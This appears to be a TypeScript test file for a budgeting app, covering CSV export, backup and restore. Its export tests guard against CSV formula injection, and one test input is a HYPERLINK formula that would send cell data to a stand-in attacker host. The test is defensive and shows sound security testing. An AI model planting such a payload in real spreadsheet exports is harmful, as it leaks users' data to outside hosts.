import { Effect } from "effect";
import { parse as csvParse } from "csv-parse/sync";
import { beforeEach, describe, expect, it } from "@effect/vitest";
import { scratch, present } from "./helpers.ts";
import type { BookInput, Scratch } from "./helpers.ts";

let s: Scratch;

let book: string;

let account: string;

let food: { readonly id: string };

let bills: { readonly id: string };

let folder: string;

beforeEach(() =>
  Effect.gen(function* setUp() {
    s = yield* scratch;
    folder = yield* s.files.makeTempDirectoryScoped({ prefix: "reeve-export-" });
    book = (yield* s.call("create_book", { name: "Test" })).id;
    account = (yield* s.call("create_account", { book, name: "Checking" })).id;
    const groups = yield* s.call("list_categories", { book });
    food = present(present(groups[0]).categories.find((c) => c.name === "Food"));
    bills = present(present(groups[0]).categories.find((c) => c.name === "Bills"));
  }),
);

const exported = Effect.fnUntraced(function* exported(
  input: Partial<BookInput<"export_transactions">> = {},
) {
  return csvParse<Record<string, string>>(
    yield* s.call("export_transactions", { book, ...input }),
    {
      columns: true,
    },
  );
});

describe("CSV export", () => {
  const payeeCell = Effect.fnUntraced(function* payeeCell(
    payee: string,
    amount: BookInput<"create_transaction">["amount"] = 10_000,
  ) {
    yield* s.call("create_transaction", { book, account, date: "2026-01-01", amount, payee });

    return present((yield* exported())[0]);
  });

  it.effect.each<[string]>([
    ['=HYPERLINK("http://attacker/?d="&B2,"x")'],
    ["=1+1"],
    ["+1+1"],
    ["-2+3"],
    ["@SUM(1+1)"],
  ])("prefixes a payee starting with %j with a single quote", ([payload]) =>
    Effect.gen(function* prefixesAPayeeStartingWithWith() {
      expect((yield* payeeCell(payload)).Payee).toBe(`'${payload}`);
    }),
  );

  it.effect("does not prefix payees without a leading trigger character", () =>
    Effect.gen(function* doesNotPrefixPayeesWithoutA() {
      expect((yield* payeeCell("Acme Corp")).Payee).toBe("Acme Corp");
    }),
  );

  it.effect("does not prefix negative numeric amounts", () =>
    Effect.gen(function* doesNotPrefixNegativeNumericAmounts() {
      expect((yield* payeeCell("Acme", -2500)).Amount).toBe("-25");
    }),
  );

  it.effect("writes Actual's columns, splits as a total and their parts", () =>
    Effect.gen(function* writesActualSColumnsSplitsAs() {
      yield* s.call("create_transaction", {
        book,
        account,
        date: "2026-01-02",
        amount: -4250,
        payee: "Grocer",
        category: food.id,
        notes: "weekly",
        cleared: true,
      });
      yield* s.call("create_transaction", {
        book,
        account,
        date: "2026-01-03",
        amount: -3000,
        payee: "Store",
        splits: [
          { category: food.id, amount: -1000, memo: "snacks" },
          { category: bills.id, amount: -2000 },
        ],
      });
      const csv = yield* s.call("export_transactions", { book, account });
      expect(csv.split("\n")[0]).toBe(
        "Account,Date,Payee,Notes,Category_Group,Category,Amount,Split_Amount,Cleared",
      );
      expect(yield* exported({ account })).toEqual([
        {
          Account: "Checking",
          Date: "2026-01-03",
          Payee: "Store",
          Notes: "(SPLIT INTO 2) ",
          Category_Group: "",
          Category: "",
          Amount: "0",
          Split_Amount: "-30",
          Cleared: "Not cleared",
        },
        {
          Account: "Checking",
          Date: "2026-01-03",
          Payee: "Store",
          Notes: "(SPLIT 1 OF 2) snacks",
          Category_Group: "Usual Expenses",
          Category: "Food",
          Amount: "-10",
          Split_Amount: "0",
          Cleared: "Not cleared",
        },
        {
          Account: "Checking",
          Date: "2026-01-03",
          Payee: "Store",
          Notes: "(SPLIT 2 OF 2) ",
          Category_Group: "Usual Expenses",
          Category: "Bills",
          Amount: "-20",
          Split_Amount: "0",
          Cleared: "Not cleared",
        },
        {
          Account: "Checking",
          Date: "2026-01-02",
          Payee: "Grocer",
          Notes: "weekly",
          Category_Group: "Usual Expenses",
          Category: "Food",
          Amount: "-42.5",
          Split_Amount: "0",
          Cleared: "Cleared",
        },
      ]);
      expect(yield* exported({ account, from: "2026-01-03" })).toHaveLength(3);
    }),
  );
});

describe("book backup", () => {
  it.effect("writes a backup and restores it as a new book", () =>
    Effect.gen(function* writesABackupAndRestoresIt() {
      yield* s.call("create_transaction", {
        book,
        account,
        date: "2026-01-02",
        amount: -4250,
        payee: "Grocer",
        category: food.id,
      });
      yield* s.call("set_budget", { book, month: "2026-01", category: food.id, amount: 10_000 });
      const path = s.path.join(folder, "backup.sqlite");
      const written = yield* s.call("export_book", { book, path });
      expect(written.path).toBe(path);
      expect(written.bytes).toBeGreaterThan(0);

      const restored = yield* s.call("restore_book", { path });
      expect(restored.id).toBe("test-2");
      expect(restored.settings.name).toBe("Test");
      const page = yield* s.call("list_transactions", { book: restored.id });
      expect(page.rows.map((row) => [row.payee, row.amount])).toEqual([["Grocer", -4250]]);
      const original = yield* s.call("get_budget", { book, month: "2026-01" });
      const copy = yield* s.call("get_budget", { book: restored.id, month: "2026-01" });
      expect(copy).toEqual(original);
      expect((yield* s.call("undo", { book: restored.id })).done).toBe(false);

      const renamed = yield* s.call("restore_book", { path, name: "Copy" });
      expect(renamed).toMatchObject({ id: "copy", settings: { name: "Copy" } });
    }),
  );

  it.effect("refuses to overwrite a file unless asked", () =>
    Effect.gen(function* refusesToOverwriteAFileUnless() {
      const path = s.path.join(folder, "backup.sqlite");
      yield* s.files.writeFileString(path, "x");
      expect((yield* s.fails("export_book", { book, path }))._tag).toBe("InvalidRequest");
      yield* s.call("export_book", { book, path, overwrite: true });
      expect(yield* s.files.exists(path)).toBe(true);
    }),
  );

  it.effect("refuses a file that is no backup", () =>
    Effect.gen(function* refusesAFileThatIsNo() {
      const path = s.path.join(folder, "nope.sqlite");
      yield* s.files.writeFileString(path, "not a database");
      expect((yield* s.fails("restore_book", { path }))._tag).toBe("InvalidRequest");
      expect((yield* s.call("list_books")).map((b) => b.id)).toEqual(["test"]);
    }),
  );
});
